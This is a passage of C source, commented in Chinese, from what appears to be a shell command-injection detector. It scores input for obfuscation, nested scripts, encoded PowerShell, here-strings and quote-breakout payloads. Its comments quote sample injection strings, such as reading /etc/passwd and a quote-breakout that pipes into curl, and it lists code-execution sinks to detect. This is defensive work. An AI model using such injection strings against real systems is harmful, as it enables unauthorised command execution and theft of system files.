        if (!strong && (wobf & OBF_ESCAPE) && (flags & CMP_WF_ESC2) && len >= 3 && len <= 16 &&
            memchr(w, ':', len) == NULL &&
            memchr(w, '/', len) == NULL && memchr(w, '.', len) == NULL) {
            strong = true;
            for (uint16_t k = 0; k < len; k++)
                if (!isalpha((unsigned char)w[k])) { strong = false; break; }
        }
        /* 以 ':' 结尾的引号词多为代码标签/映射键（case 'a':、{"k":...}），不作混淆命令判据 */
        if (strong && w[len - 1] == ':') strong = false;
        /* 引号拆分判据要求“像命令名”：仅允许命令名常见字符（字母数字 _ - . /），
         * 且字母占比过半；含 : = & ? + 空白或括号的文本（JSON 键值、URL、数学式、代码）
         * 不是混淆命令名 */
        if (strong && (wobf & OBF_QUOTE_SPLIT) && !(wobf & OBF_ANSI_C)) {
            if (len < 3 || len > 32) {
                strong = false; /* 1~2 字母的“词”不可能是值得计分的混淆命令名 */
            } else {
                uint16_t alpha = 0;
                bool ok = true;
                for (uint16_t k = 0; k < len; k++) {
                    unsigned char ch = (unsigned char)w[k];
                    if ((ch >= 'a' && ch <= 'z') || (ch >= 'A' && ch <= 'Z')) alpha++;
                    else if (!((ch >= '0' && ch <= '9') || ch == '_' || ch == '-' ||
                               ch == '.' || ch == '/')) { ok = false; break; }
                }
                if (!ok || (uint16_t)(alpha * 2u) < len) strong = false;
            }
        }
        if (strong) raise_candidate(st, CMDI_PARAM_OBF_CMD(st->hdr),
                                    "ESCAPED_OBFUSCATED_UNKNOWN_CMD", w, len, CAT_NONE);
    }

    /* 规则表外命令：记录未知命令态；后续实参累积敏感证据（系统路径/URL/临时路径），
     * 在 flush_unit 按是否处于已执行上下文（分隔符后/替换内/嵌套脚本）结算。 */
    st->cur_unknown = true;
    st->cur_cat = CAT_NONE;
    st->cmd_caps = 0;
    st->arg_facts = 0;
    st->pipe_out_len = 0;
    reset_flow(st);
    st->unk_name_ok = unknown_name_ok(w, len);
    st->glob_cmd = (flags & CMP_WF_GLOB) != 0 && w[0] == '/' && st->unk_name_ok;
    st->unk_tier = 0;
    st->unk_script_next = false;
    uint16_t nl = len < sizeof(st->unk_name) - 1 ? len : (uint16_t)(sizeof(st->unk_name) - 1);
    memcpy(st->unk_name, w, nl);
    st->unk_name[nl] = '\0';
    st->unk_name_len = (uint8_t)nl;
}

static void eval_arg_word(EvalState *st, const char *w, uint16_t len, uint16_t flags,
                          uint8_t wobf, bool isvar, const char *raw, uint16_t rawlen) {
    /* 变量常量传播：arg 位 $VAR/${VAR} 若在栈上常量表内，还原为赋值字面量再分类
     * （x=/etc/passwd; cat $x 与 cat /etc/passwd 等价） */
    char vb[CMDI_WBUF];
    if (flags & CMP_WF_VAR) {
        size_t vl = 0;
        const char *src = (raw && rawlen) ? raw : w;
        uint16_t slen = (raw && rawlen) ? rawlen : len;
        if (var_expand(st, src, slen, flags, vb, sizeof vb, &vl)) {
            st->syntax |= CMDI_SYN_VAR_EXPAND;
            w = vb;
            len = (uint16_t)vl;
            flags = (uint16_t)(flags & ~(CMP_WF_VAR | CMP_WF_VAR_ONLY));
            wobf = word_obf(flags);
            isvar = false;
        }
    }
    if (is_locally_suppressed(w, len, st, wobf)) return;
    if (wobf) st->global_obf |= wobf;
    if (flags & CMP_WF_WINVAR) { if (st->hdr->feat_flags & CMDI_FEAT_WIN_VAR) st->syntax |= CMDI_SYN_WIN_VAR; }

    /* 语义事实层：管道字面量累积 + 解码器识别（base64/xxd/openssl/内联解码脚本） */
    if (st->cur_cmd) {
        pipe_append(st, w, len);
        decoder_note_arg(st, w, len);
    }

    /* 代码执行原语的方法式调用（Lua io.popen / Python os.system / Node child_process.exec）：
     * 任意词位出现即计分（含已知命令的参数位，如 APISIX Lua script） */
    if (is_code_exec_sink(w, len))
        raise_candidate(st, 70, "CODE_EXEC_SINK", w, len, CAT_EXEC_INTERP);

    /* 运行期转义构造（printf '\NNN' / echo -e "\xHH"）：解码后若构成可执行命令串则合并上报 */
    eval_escaped_construct(st, w, len);

    /* 引号内的内嵌 shell 片段（JSON/数组字符串中的 "; cat /etc/passwd;"） */
    try_quoted_shell_fragment(st, w, len, (flags & (CMP_WF_DQUOTE | CMP_WF_SQUOTE)) != 0);

    /* 未知命令：实参证据累积 + 脚本开关（-c/-e/--command 等）后的脚本参数递归 */
    if (!st->cur_cmd) {
        if (st->cur_unknown) {
            if (st->unk_script_next) {
                if (!(w[0] == '-' && len > 1)) {
                    st->unk_script_next = false;
                    if (st->depth < CMDI_MAX_NEST_DEPTH) {
                        cmdi_result_t sub;
                        eval_stream(st->rs, w, len, &sub, st->depth + 1, true, st->decode_depth);
                        if (sub.score >= 60)
                            merge_sub_result(st, &sub, w, len, "UNKNOWN_CMD_SCRIPT_ARG");
                    }
                }
            } else if (is_script_opt(w, len)) {
                st->unk_script_next = true;
            } else if (st->unk_name_ok && len >= 3 && !isvar) {
                /* 快筛：仅以 '/'、盘符、http(s):// 开头的实参才可能是敏感目标，避免对普通词做完整分类 */
                bool maybe = w[0] == '/';
                if (!maybe && isalpha((unsigned char)w[0]) && w[1] == ':' &&
                    (w[2] == '\\' || w[2] == '/')) maybe = true;
                if (!maybe && len >= 7 && (cmdi_ci_eq(w, "http://", 7) ||
                    (len >= 8 && cmdi_ci_eq(w, "https://", 8)))) maybe = true;
                if (maybe) {
                    uint8_t at = classify_arg(w, len, isvar);
                    uint8_t t = unknown_arg_tier(w, len, at);
                    uint8_t flr = arg_tier_floor(w, len, at);
                    if (flr > t) t = flr;
                    if (t > st->unk_tier) st->unk_tier = t;
                }
            }
            return;
        }
        if (st->var_cmd && (st->hdr->feat_flags & CMDI_FEAT_VAR_CMD)) {
            /* 变量命令需“敏感实参”作证：系统路径 / 执行开关 / URL；
             * 纯变量参数（$x $y 数学式）不构成命令注入证据 */
            uint8_t at = classify_arg(w, len, isvar);
            if (at == ARG_PATH_SYS || at == ARG_OPT_EXEC || at == ARG_URL_IP) {
                st->syntax |= CMDI_SYN_VAR_CMD;
                raise_candidate(st, 95, "VARIABLE_COMMAND", NULL, 0, CAT_NONE);
            }
        }
        return;
    }

    /* PowerShell 编码命令开关：直接高分，并标记后续载荷待解码 */
    if (st->cur_cat == CAT_EXEC_INTERP && is_powershell(st, st->cur_cmd) &&
        is_powershell_encoded_opt(w, len)) {
        raise_candidate(st, CMDI_PARAM_ENCODED(st->hdr), "ENCODED_POWERSHELL_COMMAND",
                        w, len, CAT_EXEC_INTERP);
        st->pending_decode = true;
        st->pending_script = false;
        return;
    }

    /* -enc 载荷：base64（UTF-16LE 自动转换）解码后递归检测 */
    if (st->pending_decode) {
        st->pending_decode = false;
        uint8_t maxd = CMDI_PARAM_DECODE_DEPTH(st->hdr);
        if ((st->hdr->feat_flags & CMDI_FEAT_BASE64_ENC) && maxd > 0 && !(w[0] == '-' && len > 1)) {
            if (st->decode_depth >= maxd) {
                st->syntax |= CMDI_SYN_DECODE_DEPTH;
                return;
            }
            char dec[768];
            size_t dl = b64_decode_text(w, len, dec, sizeof dec);
            if (dl > 0) {
                st->syntax |= CMDI_SYN_BASE64;
                if (st->depth < CMDI_MAX_NEST_DEPTH) {
                    cmdi_result_t sub;
                    eval_stream(st->rs, dec, dl, &sub, st->depth + 1, true, st->decode_depth + 1);
                    merge_sub_result(st, &sub, w, len, "DECODED_ENCODED_COMMAND");
                }
            }
        }
        return;
    }

    /* 解释器的 -c/-e/-Command 等开关：开关自身仍按参数定级，下一个非选项参数才是脚本串 */
    bool is_sw = false;
    if (st->cur_cat == CAT_EXEC_INTERP && is_script_opt(w, len)) { st->pending_script = true; is_sw = true; }

    /* 脚本串递归解析（sh -c / cmd /c / powershell -Command / eval / awk '...' …） */
    if (!is_sw && st->pending_script && !(w[0] == '-' && len > 1)) {
        st->pending_script = false;
        st->cur_has_script = true;
        if (st->depth < CMDI_MAX_NEST_DEPTH) {
            cmdi_result_t sub;
            eval_stream(st->rs, w, len, &sub, st->depth + 1, true, st->decode_depth);
            merge_sub_result(st, &sub, w, len, "NESTED_SCRIPT_CHAIN");
        } else {
            raise_candidate(st, 130, "NESTED_SCRIPT_DEPTH_LIMIT", w, len, st->cur_cat);
        }
    }

    /* 包装器解包：env/sudo/xargs/nohup/timeout/wmic/... 的参数若为命令则二次识别 */
    if (st->cur_cat == CAT_EXEC_DIRECT && !(w[0] == '-' && len > 1)) {
        char norm[64]; size_t nl = 0;
        if (normalize_cmd(w, len, norm, sizeof norm, &nl)) {
            const CmdiSlot *slot = cmdi_rs_lookup(st->rs, norm, nl);
            if (slot && slot->category != CAT_EXEC_DIRECT) {
                bool name_obf = isvar || (flags & (CMP_WF_ANSI_C | CMP_WF_QSPLIT)) != 0;
                flush_unit(st);
                start_unit(st, slot, true, name_obf);
                return;
            }
        }
    }

    /* 普通参数定级：取该命令表中对应参数类型的 2-bit 档位最大值（不累加） */
    uint8_t at = classify_arg(w, len, isvar);
    st->arg_facts |= fact_of_arg(w, len, at);
    uint8_t tier = tier_of(st->cur_cmd, at);
    uint8_t flr = arg_tier_floor(w, len, at);
    if (flr > tier) tier = flr;
    if (tier > st->max_tier) st->max_tier = tier;
}

/* ---------- 解析器回调 ---------- */
static inline void boundary(EvalState *st, bool pipe) {
    flush_unit(st);
    if (pipe) {
        st->pipe_in_len = st->pipe_out_len; /* 管道输出成为下游输入字面量 */
        st->pipe_out_len = 0;
    } else {
        st->pipe_in_len = 0;                /* 非管道分隔（; && || 换行 关键字）清空 */
        st->pipe_out_len = 0;
    }
    st->escaped = true;
}
static void ev_list_sep(void *ctx, uint8_t kind) { (void)kind; boundary((EvalState *)ctx, false); }
static void ev_pipe(void *ctx) { boundary((EvalState *)ctx, true); }
static void ev_sub_open(void *ctx, uint8_t kind) {
    EvalState *st = (EvalState *)ctx;
    /* 仅当替换处于“会被执行”的上下文才计加分：位于另一命令的参数位（cur_cmd 存活）、
     * 处于分隔符/关键字之后（escaped），或整段输入本身即以替换开头（尚未见过任何词）。
     * 自然语言中引用的 `cmd`（如 “The `cat` command …”）不计入。 */
    bool active = st->cur_cmd != NULL || st->escaped || !st->seen_word;
    boundary(st, false);
    if (kind == 1 && active) st->sub_depth++;
}

static void ev_sub_close(void *ctx, uint8_t kind) {
    EvalState *st = (EvalState *)ctx;
    boundary(st, false);
    if (kind == 1 && st->sub_depth > 0) st->sub_depth--;
}

static void ev_keyword(void *ctx, const char *kw, uint16_t len) {
    EvalState *st = (EvalState *)ctx;
    (void)kw; (void)len;
    boundary(st, false);
    if (st->hdr->feat_flags & CMDI_FEAT_KEYWORDS) st->syntax |= CMDI_SYN_KEYWORD;
}

static void ev_assign(void *ctx, const char *text, uint16_t len, uint16_t flags) {
    EvalState *st = (EvalState *)ctx;
    (void)flags;
    if (st->hdr->feat_flags & CMDI_FEAT_KEYWORDS) st->syntax |= CMDI_SYN_ASSIGN;
    /* 赋值前缀不占命令位；字面量赋值写入栈上短变量常量表，供后续 $NAME 传播 */
    var_store(st, text, len);
    /* 其值中的命令替换已由解析器递归触发 */
}

static void ev_word(void *ctx, const char *w, uint16_t len, uint16_t flags, uint8_t pos,
                    const char *raw, uint16_t rawlen) {
    EvalState *st = (EvalState *)ctx;
    st->seen_word = true;
    if (flags & CMP_WF_IFS) { st->global_obf |= OBF_IFS_ABUSE; return; }
    uint8_t wobf = word_obf(flags);
    if ((flags & CMP_WF_GLOB) && len > 0 && w[0] == '/') wobf |= OBF_GLOB_PATH;
    bool isvar = (flags & CMP_WF_VAR) != 0;

    if (pos == CMP_POS_CMD) eval_cmd_word(st, w, len, flags, wobf, isvar, raw, rawlen);
    else                     eval_arg_word(st, w, len, flags, wobf, isvar, raw, rawlen);
}

static void ev_heredoc(void *ctx, const char *text, size_t len) {
    EvalState *st = (EvalState *)ctx;
    /* 仅解释器从 stdin 读脚本时把 heredoc 体当脚本递归；cat/tee 等数据体忽略（避免把文档当命令） */
    if (!st->cur_cmd || st->cur_cat != CAT_EXEC_INTERP || len == 0) return;
    if (st->depth >= CMDI_MAX_NEST_DEPTH) return;
    if (len > 8192) len = 8192;
    cmdi_result_t sub;
    eval_stream(st->rs, text, len, &sub, st->depth + 1, true, st->decode_depth);
    if (sub.score >= 60)
        merge_sub_result(st, &sub, text, (uint16_t)len, "HEREDOC_SCRIPT");
}

static void ev_redirect(void *ctx, const char *w, uint16_t len, uint16_t flags, uint8_t op) {
    EvalState *st = (EvalState *)ctx;
    if (flags & CMP_WF_IFS) { st->global_obf |= OBF_IFS_ABUSE; return; }
    uint8_t wobf = word_obf(flags);
    if (wobf) st->global_obf |= wobf;
    /* here-string 送入解释器 stdin 即作为脚本执行（bash<<<"cat /etc/passwd"） */
    if (op == CMP_RD_HERE_STR && st->cur_cmd && st->cur_cat == CAT_EXEC_INTERP) {
        if (st->depth < CMDI_MAX_NEST_DEPTH) {
            cmdi_result_t sub;
            eval_stream(st->rs, w, len, &sub, st->depth + 1, true, st->decode_depth);
            if (sub.score >= 60) merge_sub_result(st, &sub, w, len, "HERESTRING_SCRIPT");
        }
        return;
    }
    bool isvar = (flags & CMP_WF_VAR) != 0;
    uint8_t at = classify_arg(w, len, isvar);
    uint8_t floor_t = redir_tier_floor(at);
    if (st->cur_cmd) {
        st->arg_facts |= fact_of_arg(w, len, at);
        uint8_t tier = tier_of(st->cur_cmd, at);
        if (floor_t > tier) tier = floor_t;
        if (tier > st->max_tier) st->max_tier = tier;
    } else {
        if (st->pending_arg_cnt < 4) st->pending_arg_types[st->pending_arg_cnt++] = at;
        if (floor_t > st->pending_tier_floor) st->pending_tier_floor = floor_t;
    }
}

static void ev_overflow(void *ctx, uint8_t why) {
    EvalState *st = (EvalState *)ctx;
    (void)why;
    st->depth_overflow = true;
}

/* ==================== 公共评估入口 ==================== */
static void score_to_level(cmdi_result_t *o) {
    if (o->score >= SCORE_CRIT)        o->level = CMDI_LVL_CRITICAL;
    else if (o->score >= SCORE_HIGH)   o->level = o->obfusc ? CMDI_LVL_CRITICAL : CMDI_LVL_HIGH;
    else if (o->score >= SCORE_MEDIUM) o->level = CMDI_LVL_MEDIUM;
    else if (o->score > 0)             o->level = CMDI_LVL_LOW;
    else { o->level = CMDI_LVL_NONE; o->reason = NULL; }
}

/* 整段输入是否为单个裸命令词（忽略首尾空白；不含空白/分隔符/引号/变量/通配/路径分隔等
 * shell 语法字符——路径尾段 basename 撞命令名如 /api/v1/users/id 不算裸命令） */
static bool sole_token_input(const char *s, size_t len) {
    size_t a = 0, b = len;
    while (a < b && (s[a] == ' ' || s[a] == '\t' || s[a] == '\n' || s[a] == '\r')) a++;
    while (b > a && (s[b - 1] == ' ' || s[b - 1] == '\t' || s[b - 1] == '\n' || s[b - 1] == '\r')) b--;
    if (a >= b) return false;
    for (size_t i = a; i < b; i++) {
        unsigned char c = (unsigned char)s[i];
        if (c <= 0x20 || c == 0x7F) return false;
        if (strchr(";|&$`()<>\"'\\*?[]{}~#=/:", (int)c) != NULL) return false;
    }
    return true;
}

static void eval_stream(const cmdi_ruleset_t *rs, const char *s, size_t len,
                        cmdi_result_t *out, int depth, bool force_escaped, int decode_depth) {
    memset(out, 0, sizeof *out);
    if (!rs || !s || len == 0) return;

    EvalState st;
    memset(&st, 0, sizeof st);
    st.rs = rs;
    st.hdr = cmdi_hdr(rs);
    st.out = out;
    st.depth = depth;
    st.decode_depth = decode_depth;
    st.has_escapement = scan_has_escapement(s, len);
    st.escaped = force_escaped;
    st.prev_cat = CAT_NONE;
    st.sole_input = sole_token_input(s, len);

    static const CmdiParserOps OPS = {
        ev_list_sep, ev_pipe, ev_sub_open, ev_sub_close,
        ev_word, ev_redirect, ev_keyword, ev_assign, ev_heredoc, ev_overflow
    };
    (void)cmdi_parse(s, len, &OPS, &st, depth);
    if (!st.depth_overflow) flush_unit(&st); /* 结算最后一个简单命令 */

    if (st.depth_overflow) {
        out->score = SCORE_CRIT;
        out->reason = "SUBSHELL_DEPTH_OVERFLOW";
        out->obfusc |= OBF_DEPTH_DOS;
    }
    out->obfusc |= st.global_obf;
    out->syntax |= st.syntax;
    if (out->score > 0 && out->reason == NULL) out->reason = "CMD_ARG_MATRIX_MATCH";
    score_to_level(out);
}

/* 引号逃逸重扫：payload 用引号跳出应用层包裹（cmd 'INPUT'，INPUT="aaaa'|curl host|'"）时，
 * 引号之后的片段在真实 shell 中处于命令上下文。仅在顶层入口尝试：
 * 找到“引号后（可跳过空白）紧跟分隔符/替换”的位置，从该元字符起按已转义上下文重扫后缀。 */
static void eval_quote_breakout(const cmdi_ruleset_t *rs, const char *s, size_t len, cmdi_result_t *out) {
    size_t i = 0;
    int tried = 0;
    /* 候选位置上限 8：每个候选对后缀重扫一次（O(n)），防止重复引号输入退化为 O(k*n) CPU 放大；
     * 首个候选的后缀已覆盖其后全部内容，后续候选仅用于前面的孤立引号掩盖了后续 payload 的情形。 */
    while (i < len && tried < 8) {
        const char *p1 = (const char *)memchr(s + i, '\'', len - i);
        const char *p2 = (const char *)memchr(s + i, '"', len - i);
        if (!p1 && !p2) break;
        const char *q = (!p2 || (p1 && p1 < p2)) ? p1 : p2;
        i = (size_t)(q - s);
        size_t j = i + 1;
        while (j < len && (s[j] == ' ' || s[j] == '\t')) j++;
        if (j < len) {
            char c = s[j];
            bool meta = (c == ';' || c == '|' || c == '&' || c == '`' ||
                         (c == '$' && j + 1 < len && s[j + 1] == '('));
            if (meta) {
                tried++;
                cmdi_result_t sub;
                eval_stream(rs, s + j, len - j, &sub, 1, true, 0);
                if (sub.score >= 60 && sub.score > out->score) {
                    uint8_t obf = out->obfusc;
                    uint16_t syn = out->syntax;
                    *out = sub;
                    out->obfusc |= obf;
                    out->syntax |= syn;
                    out->reason = "QUOTE_BREAKOUT_CONTEXT";
                    score_to_level(out);
                }
            }
        }
        i++;
    }
}

void cmdi_eval(const cmdi_ruleset_t *rs, const char *input, size_t len, cmdi_result_t *out) {
    if (!out) return;
    if (!rs || !input || len == 0) { memset(out, 0, sizeof *out); return; }
    eval_stream(rs, input, len, out, 0, false, 0);
    if (out->score < SCORE_HIGH && scan_has_escapement(input, len))
        eval_quote_breakout(rs, input, len, out);
}

const char *cmdi_level_name(cmdi_level_t level) {
    static const char *const N[] = {"NONE", "LOW", "MEDIUM", "HIGH", "CRITICAL"};
    return ((unsigned)level <= 4u) ? N[level] : "?";
}
